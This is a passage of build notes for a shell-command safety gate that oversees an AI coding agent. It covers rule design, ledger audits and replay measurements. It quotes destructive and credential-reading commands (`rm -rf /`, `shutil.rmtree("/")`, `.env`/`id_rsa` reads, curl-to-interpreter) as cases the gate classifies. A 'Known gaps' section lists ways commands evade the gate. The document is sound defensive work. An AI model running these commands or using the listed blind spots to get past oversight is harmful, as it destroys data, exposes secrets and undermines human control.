  returns `{operands, absolute, entries, outsideTemp, capped, recursive, note}`.
  `CommandAnalysis.deleteScale` carries it; the gate's D-c pre-check (right
  after the manual bar is built) returns the absolute reasons before any branch
  logic, and `note` is folded into `risk.reasons` — so the count reaches the
  judge packet (`riskReasons`) and the prompt's risk line with no new plumbing.
  `operativeTokens` moved here and is shared with the gate's rm branch;
  `RM_FORBIDDEN_TARGET_RE` split into `RM_COMPUTED_TARGET_RE` (absolute) and
  `RM_GLOB_TARGET_RE` (judgeable, counted).
- **Three kinds of rule, in this order per operand.** Provenance (never
  location-dependent): computed target, quoted `~` (a literal filename to the
  shell — the tokenizer already dropped the quotes), a relative operand under a
  base the parse lost (`cd $D && rm -rf sub` → `effectiveCwds[i] === null`),
  deleting the cwd itself, and deletes fed by the shell. Location (applies only
  OUTSIDE the temp zone): escaping above the base, root-level. Then the count:
  aggregate outside-temp reach over `DELETE_SCALE_ABSOLUTE` → absolute.
- **The zone rule beats the location rules, and that is a visible
  consequence.** `rm -rf /tmp` is judged (as D11 already ruled — the test that
  says so is back), and so is `rm -f /tmp/*`, and `cd /tmp/x && rm -rf ..`
  (probe: judged, note `deletes 1607 files, recursive` — the judge sees the
  reach). Everything the strict-zone decision put in the informational half is
  informational whatever its shape; the floor keeps its grip on `/`-rooted and
  above-the-cwd targets inside temp only because those land outside the zone
  (`cd /tmp/x && rm -rf ../..` → root-level stop).
- **A glob's root is not its target.** Two places had to learn this: the gate's
  self-delete bar (a pattern rooted at the cwd deletes its ENTRIES, and the
  shell never expands `*` to `.`) and the root-level bar (a glob is root-level
  only when rooted at `/`). Reach counts the absolute PATTERN; `operands[].resolved`
  keeps the static root, which is what the bars and the zone test are checked
  against.
- **The reason names the number that triggered it.** `delete scale (63 files
  outside temp dirs, recursive)` counts the outside-temp reach (the bar's own
  quantity); the packet note counts the total. Probe with one temp and one
  outside segment: reason `delete scale (63 files outside temp dirs,
  recursive)`, note `deletes 124 files, recursive`.
- **Defects the probe found, fixed in the same commit.** (1) `rm -f wp90023543_*.jpg`
  in `/tmp` stopped as "the working directory itself" — a glob's static root
  was being read as its target. (2) reach counted the static root instead of the
  pattern, so `rm logs/*.log` (60 matches) counted 1 and judged. (3) pipeline
  stages were never scanned — `CommandAnalysis.segments` is NOT `|`-split
  (`stageTexts` is), so `cat f | xargs rm` was invisible until the scan moved to
  stages. (4) `xargs rm` still judged after that: `getDelegatedCommand` resolves
  the wrapper away, so the mass-form check saw `rm` with no operands — the rule
  now keys on the TYPED first word (`xargs`) plus the OPERATIVE verb, which is
  also what keeps `xargs -0 ls` out of it. (5) self-delete is checked before
  escaping and root-level, so `rm -rf ..` names the escape and
  `rm -rf ../dsprobe` names the self-delete instead of a bare `/tmp`.
- **No double mass-bar for rm.** `system-evaluator`'s `glob matches N+ files
  (mass deletion)` / `entire tree deleted` notes are already filtered in the rm
  branch by `RM_RISK_REASON_RE` (they reach the judge as risk text, not as
  stops), so D-c's count is the only mass bar on rm-shaped commands. Its
  `LARGE_DIR_THRESHOLD` = 100 still feeds the non-rm risk path untouched.
- **Tests retuned to the new cut** (`test/dspa-gate.test.ts`): "blocks
  non-explicit targets" → "blocks non-static targets" (the two glob rows moved
  to the count rules); tilde+glob in-base judged, quoted tilde → `delete target
  not static`; `rm --no-preserve-root /` → `--no-preserve-root -rf sub` (a
  bounded target, so the stop is the flag, not the root-level rule the scale
  module now owns); D16's rm row `rm -rf *` → `rm -rf $D`. New `describe`
  covers one case per D-c shape plus the note's arrival in `risk.reasons`.
- **Measured.** 520-row ledger replay back-to-back against HEAD: **1 flip,
  stop→allow** — `cd /tmp && rm -f wp90023543_*.jpg && magick …`, the only row
  in the corpus that HEAD's rm explicitness bar stopped — **0 allow→stop**, 0
  other reason changes. Suite: 4264 passed | 1 skipped (baseline 4257, +7).
- **Replay gotcha, new: capture both sides back-to-back.** Comparing against a
  baseline captured hours earlier showed a bogus flip (`network egress (git
  fetch)` → allow) and 5 bogus reason changes: path resolution reads the live
  filesystem, and directories that did not exist at capture time now resolve as
  writes. Same-fs-state A/B (`git stash` the change, replay, restore, replay)
  is the only honest comparison.

### Step 4 build notes (2026-10-20)

- **What was built.** `MissFact {kind: "unresolved"|"outside-path"|"base-write",
  token, prefix, role}` and `misses?: MissFact[]` on the stop variant of
  `DspaGateResult`; `staticPrefixOf` (cuts at `DYNAMIC_SEGMENT_RE`, a relative
  path anchors to nothing); the exported `intentGuardFaults(misses, reported)`
  (§4.1/§4.2/§4.3); `tryIntentOverMiss` in `gate/fallthrough.ts` (one stage-2
  call, no stage 1); `unresolved.jsonl` gained `intent-allowed` /
  `intent-declined` outcomes plus `missKind` / `guard` (§7, step 5 finishes the
  fields). Tests: `test/intent-floor.test.ts`, 21 cases — the §2 classes, the
  §4 guards on the sampled report shape, and the fall-through end to end.
- **A stop's decision never moved.** 520-row replay back-to-back against HEAD:
  **0 flips, 0 reason changes.** `misses` is metadata the prompt path ignores;
  the only prompt-behavior change is behind `tryIntentOverMiss`.
- **Miss = the WHOLE stop.** Facts are attached only when every part of the
  stop is miss-class: a concrete write operand outside the write bar
  (`writeOpDirs.length > 0`) blocks them (D-g), and so does one location with
  no static anchor. Facts come from the outside SET, not from the resolution
  loop, so a stop in the middle of the D7 pass still names every unknown
  location the command has — the alternative leaves the §4.2 hole open.
- **The write-bar block moved ABOVE the D7 sentinel pass** (gate/dspa-gate.ts,
  now ~:864). Two reasons: the sentinel stop now carries `writeOutside` so the
  grant offer works there too, and the fact builders need `writeOpDirs` /
  `baseOut` before any branch decides. One computation, one `writeOutside`;
  the D19 site keeps a pointer comment instead.
- **Stage 1 is skipped for miss stops** — D22's skip inverted. Stage 1 is
  eval-locked out of path reports (`judge/judge.ts`), so it cannot answer the
  question this stop asks; the one stage-2 call replaces the stage-1 call these
  rows used to spend (§3.4 cost accepted). A declined row now carries the
  stage-2 verdict instead of stage-1's.
- **Decline order = the order of blame.** Judge failure → the judge's own
  `writes` report against the manual write bar (D-g, identical `write outside
  base (…)` stop) → the verdict's authority → the §4 guards. The ledger's
  `guard` field names what DECIDED, and a denial decides by itself. The
  judge-ledger `paths` line is written only when the miss actually ran through
  the floor (D17's probe stays clean).
- **§4.1 widened by a probe finding.** `> /Users/u/out/$D/f` produces an
  `outside-path` fact with role `write`, not an `unresolved` one (the parse
  knows the static part), and static analysis has no `writePaths` entry for it
  — so the write-role check now covers every miss kind except `base-write`.
  Without that, intent could have cleared an out-of-bar WRITE, which is exactly
  what D-g forbids.
- **Measured (520-row corpus, 310 stops).** **273 stops carry misses**: 256
  `outside-path:read` alone, 10 `base-write:write` alone, 5 both, 2 with an
  `unresolved` fact. The 37 that do not: 22 `untrusted package`, 5 `network
  egress`, 5 `touches paths outside base` with a write shape, 3 concrete
  `write outside base`, 1 `full filesystem scan`, 1 unanchorable `$fi`. Of the
  273, **269 are clearable** by a cooperative approve/low verdict (report
  naming each prefix); the 4 that are not are all the pseudo-fs credential
  ceiling (`/proc/<pid>/smaps_rollup`-class reads). Corpus shape for step 5:
  the `base-write` class is entirely `cd DIR && sed -i …` / `… && python3 -
  <<EOF` — the operator editing files in a repo outside the cwd.

### Step 5 build notes (2026-10-20)

- **Built; step 6 (the docs above + the 3.40.0 release heading) closes the
  program and changes no decision.**
- **What was built.** `URL_SHAPED_RE` (`^[a-z][a-z0-9+.-]*://`) dropped in
  `sanitizeJudgePaths`; the §4.4 cause rule in `judgePathReport` (no concrete
  floor path → the miss stays a `floorMiss`, `contextMisses` empty);
  `MissFact.confirmedPrior` (filled where the confirmed state is known — at the
  stop, in the gate's fact builders); `answeredMissPaths(miss, reported)` as the
  §4.2 match set, shared by the guard and the ledger; `UnresolvedLogEntry.judgePaths`
  / `.confirmedPrior`.
- **3.55.1: the fact could not witness its own success.** `confirmedPrior` is
  filled at a STOP, so the row written when the gate PASSES on a confirmed
  resolution — the convergence end-state, `outcome: "auto-allowed"`, the
  `pd.unresolved` branch in `gate/fallthrough.ts` — carried `llm` and
  `persisted` and no `confirmedPrior`, and the 2026-11-15→11-20 corpus read
  0 true of 127 real rows while five of those rows showed the mechanism firing.
  The branch now writes the field: it holds the store, and nothing on the
  auto-allow path stores a resolution (the only writer is a prompt click), so
  its lookup can only find a PRIOR grant.
- **Why `confirmedPrior` lives on the fact, not on the log call.** The gate is the
  only place holding `store.getConfirmedResolution` at the moment of the stop;
  threading the store through the logging path would let the row and the decision
  read different states. `confirmedPrior` is also honest per CLASS: for an
  `unresolved` fact it asks the token itself, for a location fact whether any
  confirmed dir covers it — and a confirmed dir that IS outside the bar arrives
  as an `outside-path` fact, which is exactly the case worth separating when
  mining (the operator already vouched for the place; the parser lost it).
- **A step-4 defect, found by writing the ledger assertions.** `tryIntentOverMiss`
  called `logJudgePaths` and `dspaAutoAllowed`'s stage-2 pass called it too, so an
  intent ALLOW wrote the SAME `paths` line twice into `judge.jsonl` — double-count
  in `log-inspect dspa --paths`. Step 4's test asserted
  `.some(l => l.kind === "paths")`, which is true at one line and at two, so it
  passed; the redundant call is gone and the test now asserts the count is 1.
- **Measured (live ledgers, not replay).** `judge.jsonl`: 51 `paths` rows, 1
  carrying the mangled URL (`/mnt/Ndr/Projects/http:/127.0.0.1:8080`,
  2026-10-18T14:17:23) — the §4.5 evidence, live in the corpus rather than
  hypothetical. 8 rows have no concrete floor path and **6 of those carried
  `contextMisses`** → §4.4 reclassifies 6/51 rows from context bleed to floorMiss;
  5 of the 6 are `npx vitest` / `tsc` runs where the judge named the project dir
  while the floor named nothing, i.e. the parser gap the mis-classification hid.
  `unresolved.jsonl`: 7 of 37 `gate-stop` rows had a confirmed resolution in
  effect — the population `confirmedPrior` will separate. The first live intent
  rows already exist (2 rows, 2026-10-20T01:21/01:26: an `outside-path` READ of
  the global `tsc` binary, cleared) — step 4 working in the real session.
- **520-row replay back-to-back against HEAD: 0 flips, 0 reason changes** — as
  expected: nothing here touches the gate's decision, only what is recorded
  behind it. Suite: 4290 passed, 1 skipped (+5).

### Step 6 build notes (2026-10-20): the docs that still said Q1

Docs and release only, as planned — no behavior change, no test change.
`docs/dspa-redesign.md` carries the reversal at every site that stated the
old rule: the status line, the D1 hard-floor table row, the D7 point-4
paragraph ("floor stop, never judgeable" — flipped back, with the write bar
named as what stays absolute), D8's "what did NOT change" line, D11.4 (the
scope class is no longer merely advisory) and D11.6, the tier-1 path-resolver
paragraph, and Q1 itself in §5. `docs/architecture.md` gained the live-state
contract: the floor's stop list splits **bars vs misses**, `misses[]` and
`tryIntentOverMiss` are described where stages 1-2 are, the D16 advisory rule
is scoped to stops that reach the prompt, and the `unresolved.jsonl` entry
lists the five outcomes. The historical line numbers in this document's header
became section names so they stop drifting.

### 3.41.0 build notes (2026-10-21): the prefix-less miss corpus

**The defect.** 12 `outcome:"gate-stop"` rows in `.log/unresolved.jsonl` (5
unique commands) all read `reason: "runtime location unresolvable (<tok>)"` and
— probed at HEAD — carried `misses: NONE`, so intent was never asked and the
operator was prompted every time. Cause: `withMisses`' veto
`all.some(f => f.prefix === "")` returned `{}` (no misses) whenever ANY part of
the stop had nothing static about it. For an unbound loop ref or an unbound
single-letter ref that is the normal shape, so the whole class was locked out.
The veto is now `writeOpDirs.length > 0` only — the one part of a stop that is
never relaxable (D-g's concrete out-of-bar write operand).

**What shipped.** (a) Two deterministic bindings, so fewer commands need a judge
at all: non-path special parameters (`$?`, `$!`, `$$`, `$#` whole-value; plus
`$SECONDS`/`$LINENO`/`$RANDOM`/`$pipestatus` by name) resolve to a `cwdLocal`
value instead of an opaque path token (`analysis/var-resolution.ts`), and an
unquoted `~/…` root token is tilde-expanded before the known-root test in
`isAllowedRootToken` (`analysis/bash-parser.ts`), so `~/x/*` behaves like its
absolute spelling. (b) `prefix: ""` facts are carried and answered by the path
resolver in-bar (§4.2 amendment above). (c) The two anchor fixes (§4.2 notes
above). (d) Ledger: `dspaAutoAllowed` takes `answers`, so an `intent-allowed`
row for an unanchored token names the answer it cleared on.

**Measured, deterministically (no judge, `/tmp/hmiss3.mts` over the 12 rows'**
5 unique commands): 1 of 5 no longer stops at all (`gate.ok: true` — the
special-parameter fix), 4 of 5 now carry 1–3 miss facts each (was `NONE`), so
they reach intent; whether they CLEAR depends on the resolver binding the token
in-bar, which the probe cannot simulate. Two of those four also carry a
`base-write` fact (they `cd` outside cwd and write there) — relaxable per D-h.

**Test debt found.** Two tests at HEAD asserted this behavior and were not
really exercising it: §4.1's "the base-write proxy may" case and the D-h
end-to-end — their stop carried no misses at HEAD, so the intent path never ran
(the first passed vacuously; the second was a real Darwin failure). Suite:
**4320 passed / 7 failed** at 3.41.0 vs **4290 / 9** at HEAD — same Darwin
`/etc`→`/private/etc` realpath artifacts, 2 of them fixed here, +21 tests
(`test/opaque-binding.test.ts` 9, new intent-floor describe 12).

**Deviations from the grill record.** `$OPTARG` was DROPPED from the special set
(an option's argument may legitimately be a filename — binding it as non-path
would hide a path). G-d was implemented as tilde-expansion of the root token,
not as pinning an absolute glob to its parent dir: pinning is unsound (a symlink
inside the glob's dir can escape the pin), and `isAllowedRootToken`'s existing
realpath/glob-match verification is the machinery that already proves the claim.
Measured before/after: `for f in /Users/…/.pi/agent/*.log` was already exempt;
the `~/` spelling was not.

### 3.42.0 build notes (2026-10-22): the location an allow cleared becomes a bar entry

**The report that opened this.** `ls -la ~/Strata` in a session whose cwd is
elsewhere: every repeat of that command paid an uncached stage-2 intent call
(D-f's "repeats are uncached by design"). The operator's expectation — "prompt
me once, then fast track" — is what a manual-mode prompt already delivers via
Always (paths); the intent pass had no equivalent, so nothing converged.

**Ledger evidence** (`.log/unresolved.jsonl`, 156 rows at build time): 128 rows
are `intent-allowed`, and they are concentrated — 60 name one token
(`~/Strata`, spelled expanded in the rows), 9 a NAS-shelf dir (`<nas>/Pi`).
Rows/day vs distinct tokens/day:
36/19, 60/24, 32/8. 30 of the 128 rows are byte-identical command repeats
(98 distinct commands). So the cost is not a long tail of one-off lookups; it
is a handful of locations re-asked about.

**What shipped.**

- **A — `halter.readDirs`** (settings-ext.json, `halter` namespace): operator
  scope grants appended to `config/path-rules.ts → allowedReadPaths` at
  activation (`registerAllowedReadDirs`). Dirs only, `~` expands, `/` and
  relative entries and existing regular files are refused. The bar is shared,
  so one entry widens manual AND dspa: a read inside it auto-allows and takes
  **no judge call at all** (reads are never dspa-converted —
  `gate/conversions.ts`). There is deliberately no `writeDirs` key: a durable
  write grant hand-edited into JSON is G3's bad click with nobody in the loop.
- **B — the learned session grant** (`learnedReadGrants` in
  `gate/fallthrough.ts`): when an intent allow clears a stop, the dirs of that
  stop enter the session READ bar via the same generator the prompt's
  "Always (paths)" option uses (`RuleGenerator.generatePathsOnlyRules`), so the
  grant shape is identical — the DIR, not the file, so siblings converge. The
  store tracks them separately (`addLearnedReadDirs` /
  `listLearnedReadDirs` / `forgetLearnedReadDirs`): they are not clicked
  grants, and the UI must be able to tell them apart.

**Four boundaries** (all in `learnedReadGrants`, tested):

1. only a stop that carried an `outside-path` fact — the FLOOR named the
   location. A resolver answer for an opaque token mints nothing (§4.2's
   omission hole);
2. no write-shaped fact — a `base-write` proxy means the subject is a write
   under a cd-named base, and the analysis write set can be empty for it
   (`cd /etc && sed -i … hosts`: the only dir the prompt data carries is the
   base itself, in its READ tier);
3. READ tier only (D-g) — the WRITE tier is never taken from a verdict;
4. session-scoped — volatile store, cleared by `store.reset()`;
   `/halter-forget` clears exactly the learned ones and never
   `halter.readDirs` or a clicked grant.

**Visibility** (D-f promised a bad class is visible without a toggle — it is):
a toast per newly learned dir (`✓ session read grant: ~/Strata —
/halter-forget clears`), a separate widget segment `R intent`, and
`grantedDirs` on the `intent-allowed` ledger row (§7, amended below).

**Deviation from the grill record (D-f).** D-f said nothing a judge answer
teaches about a location is persisted, and §9's known-gap line claimed a
repeat therefore pays again. That is now narrower: a repeat of a stop whose
location the FLOOR named is answered by the bar, not by the judge. D-f's
substance survives — no toggle, no mode, no new setting, nothing durable, and
a resolver answer for an unanchored token still records nothing. What changed
is that a verdict is allowed to *converge* the same way a click does, one
session at a time.

**Measured before/after** (deterministic A/B probe, `/tmp/hgrant-probe.mts`
over those 128 ledger rows — real `decide()` + `checkDspaGate`, no judge call;
fitted to this ledger, so read it as this machine's shape, not a general
rate): fresh store — 127 of 128 rows reach the uncached stage-2 intent pass.
Seeded with the 8 hottest dirs in the read bar — 78 rows auto-allow with no
judge call at all, 14 pass the floor (stage 1 only), **35 still need the
intent pass**: a 72% drop in stage-2 intent calls for this corpus. The rows
that keep costing are genuinely one-off (`/proc/meminfo`, `/opt/cuda/bin/nvcc`,
`~/.zshrc`) — which is what the design wants: unlearned locations stay cheap
in count and expensive in attention.

**Safety probe** (`/tmp/hgrant-safety.mts`, now a test in
`test/dspa-gate.test.ts`, "the ceiling survives the grant"): with a grant
registered, `cat <dir>/.env` still stops on `credential pattern (.env)`,
`rm -rf <dir>/logs` and `echo > <dir>/f` still stop on `write outside base`. A
widened read bar moves no other bar.

**Re-scoped 2026-11-16 (`docs/dspa-credential-vouch.md` stage 8).** That
headline stopped being the whole truth when the accreditation made ONE click
record a session read grant AND an accreditation (V-d): from the store's
outside the two operator answers now look alike, and the credential floor is
no longer permanently immovable. The probe keeps its original assertion and
grows the half that discriminates, in a second test sharing the fixture — real
scan, real temp dir, since a clearance that worked because a test hand-wrote
the findings would be worthless. Read grant and NO accreditation →
`cat <dir>/ca.pem` stops, and the stop names the dir it wants (`accreditDir`);
accredited → cleared, for the judge to decide; `id_rsa` and `.env` in that same
accredited dir → still stopped, offering nothing (V-c: the ceiling outranks the
grant, and an env file is name-shaped whatever it ends with); a write to the
accredited `ca.pem` → still stopped (V-d). The read bar moved nothing in either
phase, which is the point: **the accreditation is what moves the credential
floor, and it moves nothing else.**

**Suite:** 4341 passed / 0 failed on Linux at 3.42.0 (HEAD measured in the
same run: 4327 / 0 — the "7 failed" in the 3.41.0 notes are Darwin
`/etc`→`/private/etc` realpath artifacts and do not fire on Linux). +14 tests:
`test/intent-floor.test.ts` new describe 4 (incl. the two-run no-judge case),
`test/dspa-gate.test.ts` 3 (config grant: normalization, bar entry, ceiling),
`test/store.test.ts` 4, `test/widget.test.ts` 1, `test/halter-settings.test.ts`
2. Harness fidelity fix found on the way: `test/intent-floor.test.ts`'s `run()`
now carries `analysis.prompt.outsideDirs`/`outsideWriteDirs` onto the prompt
data (as `decide/bash-rules.ts` does) and passes the WRITE predicate — without
those the grant-derivation path could not be tested at all.

### 3.42.2 build note (2026-10-23): a write-shaped stop moves the prompt's WRITE tier

A DSPA stop whose subject is a WRITE — the D18 base-write proxy, or the D-h stop
on the stage-2 `writes` report (`gate/fallthrough.ts:296`) — names dirs that the
prompt data's tiers did not carry: `outsideWriteDirs` is filled by the ANALYSIS
only, so a write the judge reported, or a write stopped at the manual bar while
analysis saw no out-of-bar operand, left the tier empty. `Always (paths)` minted
`readDirs` (its generator splits tiers correctly — `decide/rule-generator.ts`
G3 — from data that had none), and `dirGrantLabel` said `Read <dir>/*` for every
dir. Measured on the ledger's own commands (`/tmp/halter-replay.mts`, real
`decide` + `checkDspaGate`, no judge call): a `readDirs` grant leaves the floor
stopping `write outside base (…)` — the same command prompts again — while a
`writeDirs` grant (which implies read, `store.isInsideAllowedDir`) clears it.
So the highlighted row was the click that could not converge.

Built: `ui/prompt-flow.ts` merges the stop's `gate.writeOutside` dirs into the
prompt data's WRITE tier (`grantDecision`) for both the prompt and the paths
mint; the label is per kind (`Write <dir>/*`, `Read … + Write …` when mixed); a
dir a D18 stop names prints one ⚠️ line; and the `Allow writes … (session)` row
is dropped when the paths row on the table already mints those dirs as writes.

D-g holds: §8 rule 3 ("the WRITE tier is never taken from a verdict") is
untouched — no verdict writes to the tiers. What moves the tier is a STOP the
floor or the cascade already raised, and the bar still moves only when the
operator clicks; the grant stays session-scoped and never learned.

### 3.49.0 build note (2026-11-01): the write bar stopped judging payload writes

Ledger audit, window 2026-10-24 → 2026-11-01T07:00Z (757 decision rows, 35 judge
rows). Three defects, each decided in the grill before building.

**F#1 — §4.1's write-role test swallowed the judged half of every payload write.**
It keyed on the miss's `role`, and the parse's `writePaths` cannot tell an OPERAND
write from one it read out of a code body's TEXT — so `python3 -c "open('/x/db','w')"`
met D-g's absolute rule and no judge was ever asked. Measured: 4 of the 7
`write outside base (…)` / `touches paths outside base (…); writes …` stops in the
window came from a `-c`/heredoc payload (an image crop under `/mnt/Ndr/Download`, a
GGUF header in `~/Strata-data/models`, a `POST /models/load` body, an edit inside
`~/.pi/agent/extensions/`); none reached a judge.

Built: `parseCommand` reports the ORIGIN as well as the location —
`bodyWritePaths` = the writes ONLY a body names (a location the operand structure
also named stays an operand write, the stronger evidence) — carried onto
`CommandAnalysis`, and the gate turns it into the new miss kind `body-write`,
exempt from §4.1 like `base-write`. Two things stay absolute, both deliberate:
a write the command's own shape minted (`> f`, `tee f`, `sed -i f`) — the sentinel
that drops the whole miss set is now `operandWriteOutside`, not `writeOpDirs.length`;
and a write at a dir the operator made quiet for READING only (`~/.pi`, a
`halter.readDirs` entry) — `config/path-rules.ts` already states that a read grant
never makes writes judgeable, and the grill kept pi's own settings and extensions
out of what intent may clear. Enforcement did not move: it is still D19's
`writeOutsideStop(pd, store, v2.writes)` on both fall-through paths. e2e
(`test/intent-floor.test.ts`): a judge that names the write is stopped by its own
report (`guard: reported write outside the write bar`), and the `unresolved.jsonl`
row carries `missKind: "body-write"`.

**F#3/#4 — the ledger blamed the judge for locations the command itself named.**
`judgePathReport` puts a path in `contextMisses` when the floor's `floorPaths` did
not carry it, i.e. it reads "the judge mentioned a place the parse never saw".
Measured: 26 `contextMiss` entries in the window, 7 of them carrying their text
verbatim in the command — 4 `/mnt/Ndr/Download/Untitled.jpg` rows (the payload
assigned the path to a variable before opening it, so the parse never minted it)
and 2 rows that were simply the base a `cd` had set. Built: `JudgePathFloor`
receives the command text (`commandText`, fed from `pd.command`) and a candidate
path that appears in it verbatim goes to `floorMisses` — only a pure
session-context echo stays `contextMisses`; and `analysis.effectiveCwds` join the
floor set (ledger-only, deduped) so a `cd` base is no longer reported as a blind
spot, an unresolvable `cd` still is. Only the verbatim test shipped: the "relative
form under a known dir" branch the audit proposed is provably dead — anything under
a dir already in the floor set is covered by that set.

## 9. Out of scope here

The unbuilt grill items G8–G11/G13 from the ledger round (loop in-list taint
threading, coarse fetch-form signature grants) are unaffected. The pid-value
binding and pseudo-fs bar entry of §5 are alternatives to this proposal for
the same corpus, not part of it.

### Known gaps carried here from the ledger rounds (filed 2026-10-19)

Still fail-open / invisible to the floor:

- script-body runtime-assembled paths — `BODY_PATH_RE` matches literal
  absolute-looking paths only (`analysis/bash-parser.ts`);
- paths inside a nested `bash -c` payload never reach `floorPaths`;
- `echo /etc/hosts | xargs cat` → `paths=[]`;
- `tmux -S` / `-f` path-blind;
- `cd <outside> && git/make` does not flag the base — `baseAccessPath` gates
  on `pathAwareCommands` (`analysis/cwd-tracking.ts`); re-verified
  2026-10-17 post-G1/G2: `cd /etc && git status` still ALLOWs;
- `dd if=/of=` path-blind (it always stops on the dangerous pattern anyway —
  since step 2a, on the absolute bar with a reason that says so).
- A destructive verb inside an inline code BODY is not an rm SEGMENT: `sudo -u
  root sh -c 'rm -rf /'` and `python3 -c 'import shutil; shutil.rmtree("/")'`
  are judged on the text alone (the judge sees the body, D11). Step 3 did NOT
  close this: `assessDeletes` scans the top-level parse's STAGES
  (`stageTexts`), never a body, so a root-ish target inside a body earns no
  flag. The scale module's shape rules are the natural place to extend when it
  is built — the same `DeleteSegment` list, fed with body stages.
- The download-and-execute bar cannot tell a payload from a data response: `curl
  https://api.io/x | python3 -c 'json.load(sys.stdin)'` stops absolutely. Only
  loopback locality is exempt (`isLoopbackEgress`); that boundary is deliberate.
- A program FILE's TEXT is never read: `sed -f x.sed`, `awk -f prog.awk` (and the
  glued `-fprog.awk`) stop on the FLAG, but neither the floor nor the judge ever
  opens the file, so the ruling is on the flag alone. Deliberate — decided
  2026-10-31 while adding the awk program rules: keep it stop-only like sed's,
  rather than widen the shared operand scan for a rare form. The inline forms are
  NOT blind (`-e`/`--source`, `s///e`, awk's program argument): their text rides
  in the command and is pattern-checked.

### Filed 2026-10-26 from the same corpus (both decided the same day — L2 and L5 below)

- A brace ALTERNATION operand is ONE token to the parser, so the floor knows its
  literal text and no location it names: `ls ~/{Applications,apps,bin,.local/bin}`
  yields `paths=["$HOME/{Applications,apps,bin,.local/bin"]` and no real
  dir. 3.44.0 stopped the DAMAGE (that dirname is no longer minted into the
  session READ bar — a grant no run can match, so the command re-stopped forever)
  but not the blindness. The fix is the floor's: expand a group into its
  alternants and feed the path/dir sets (`braceVariants` in
  `analysis/credentials.ts` is the existing helper). It grants whole dir trees
  from one token, so it needs the same care as a `readDirs` entry.
- An env var the shell would bind is invisible to the floor: `$XDG_RUNTIME_DIR`
  (→ `/run/user/1000`) stopped twice on 2026-10-25 — `intent-declined` at
  15:41:39 with guard `unanchored location unanswerable` (the floor has no base
  to anchor a judge answer on) and a deterministic `gate-stop` at 15:41:41 for
  `wayland-1` and `.X11-unix`. `analysis/
  var-resolution.ts` refuses env values on purpose ("anything the environment can
  hold a path in"), so binding one value is a policy change — it needs a HOME-style
  reassignment guard (`XDG_RUNTIME_DIR=/evil ls …`) before it is worth building.

### Filed 2026-10-28 from the detached-launch incident (three seams closed, 3.46.0)

`cd /tmp/… && setsid nohup sh -c 'sleep 15; sh /tmp/…/new4096.sh' >/dev/null 2>&1
& sleep 1; echo launched` — the judge packet carried no script content:
`decisions.jsonl` `judge: declined (stage 2)` with reason `cmd setsid -c`, and
`judge.jsonl` `floorPaths: []` against `judgePaths: ["/tmp/…/new4096.sh"]` with
the same path in `floorMisses`, so the floor scored its own blind report as a
miss. Three seams, all closed and pinned: `setsid`/`nohup` were absent from
`wrapperCommands`, so the segment named NO program to any verb-keyed consumer
(severity `null`, `reasons: []`, `paths: []` — the residual the gate documents as
"invisible to both layers" had a worse instance than `time git push`); the same
set feeds the shared operand scan (`config/script-operand.ts`), so the wrapped
interpreter named no payload either; and that scan aborted at `-c`, so a stage of
the body handing off to a file was never identified. `shellBodyStages`
(`config/bash-patterns.ts`) is now one helper for both body consumers.

Still open from the same command, deliberately unbuilt:

- **A `cd` inside a backgrounded list is dropped.** `analysis/cwd-tracking.ts`
  does `if (seg.backgrounded) continue;` — the segment is skipped entirely
  instead of threading its cd locally — so `cd X & ls` leaves no base for the
  rest of that list. Re-basing a backgrounded list moves cwd bases broadly; it
  needs its own measured replay diff (the 15-path diff of this step is the
  shape of that proof).
- **A wrapper's quoted command argument names nothing.** `watch -n 5 'python3
  job.py'`: `scanOperands` stops at a token containing whitespace on purpose —
  the string is a command line for the wrapper's own shell, not an operand of the
  outer verb. Naming it means deciding, per wrapper, which arguments are command
  lines.
- **The rest of the wrapper word class** (`time`, `doas`, `pkexec`, `unshare`,
  `chrt`, `taskset`): unmeasured, so unjoined. Each is a table edit plus a
  replay diff, not a new seam.

### Decided 2026-10-26 in the location-model grill (step 1 → 3.45.0, step 2 → 3.47.0; L5–L6 unbuilt)

Goal of that grill: ONE record per path word in the command text, so the floor
stops re-deriving structure from strings. Measured on 3.44.1: 15
`path.dirname` sites across 7 files, 5 separate "is this inside that folder?"
tests, 18 hand-written `x === r || x.startsWith(r + "/")` comparisons. The holes
that class already produced: a granted dir cut out of the middle of a `{a,b}`
group, which can never bind (3.44.0), and an anchor computed twice that
disagreed with itself, which reported a blind spot that did not exist (3.44.0).

- **L1 — the unit is the WORD, not the finished path.** One record per word
  holds: the word as typed; the locations it can become; the folder it must sit
  in when the last part cannot be named (what `staticPrefixOf` computes today);
  what kind of word it is (exact, wildcard, `{a,b}` group, unbound `$VAR` /
  `$(…)`, or under an unknown base folder); and whether the command reads or
  writes it (the role rule, §"Argument roles"). Every path list the gate, the
  prompt and the ledgers read is BUILT from these records — never re-derived
  from the text where it is used. The word stays the identity: that is already
  how `store.confirmResolution` keys a grant (a grant vouches for the spelling,
  never for a path it never saw).
- **L2 — a `{a,b}` group opens into the real words it names.** `ls ~/{a,b}`
  becomes `~/a` and `~/b`, each judged on its own, so the prompt names real
  folders and an approval can remember a folder that exists. Limits: at most 16
  words out of one token, nesting no deeper than 3 (`SUBST_MAX_DEPTH` already uses
  that number for substitution nesting). Past either limit the word names an
  unreadable location, which is what 3.44.0 does with every group today — so the
  refusal stays as the fallback and a range like `{1..200}` is honestly refused.
  The arithmetic already exists for the credential scan (`braceVariants`,
  `analysis/credentials.ts`): the path model uses it, and the per-token brace
  refusal in `command-analysis` goes away with it rather than staying behind it.
- **L3 — what an approval remembers is the fixed part of the word.** Everything
  before the first unreadable part: `~/notes/*` remembers `~/notes`, and the
  branches of a group are remembered one per branch. A read word remembers a READ
  folder only (unchanged: a learned folder never moves the write bar, and a write
  needs an explicit click). Today that is `outsideDirs`, the folder of each path
  cut at the last slash (`decide/rule-generator.ts:70`); it becomes one function
  over the records.
- **L4 — every path is in real-disk form before it is stored or compared.**
  `resolvePathReal` (`analysis/path-analysis.ts:53`) is the only normalization: it
  follows symlinks, and for a path that does not exist yet it resolves the deepest
  folder that does exist and re-appends the rest (memoized, so the cost is already
  paid). One `under(a, b)` answers "is this inside that", and it refuses an input
  that has not been through that form — a loud failure instead of a quiet wrong
  answer. It replaces 5 hand-written containment tests and 18 inline
  `x === r || x.startsWith(r + "/")` comparisons, and with them the class of bug
  where the gate's answer and the ledger diagnostic's answer disagreed about the
  same token (3.44.0).
- **L5 — a short named list of environment values may be bound:**
  `$XDG_RUNTIME_DIR`, `$XDG_DATA_HOME`, `$XDG_CONFIG_HOME`, `$XDG_CACHE_HOME`,
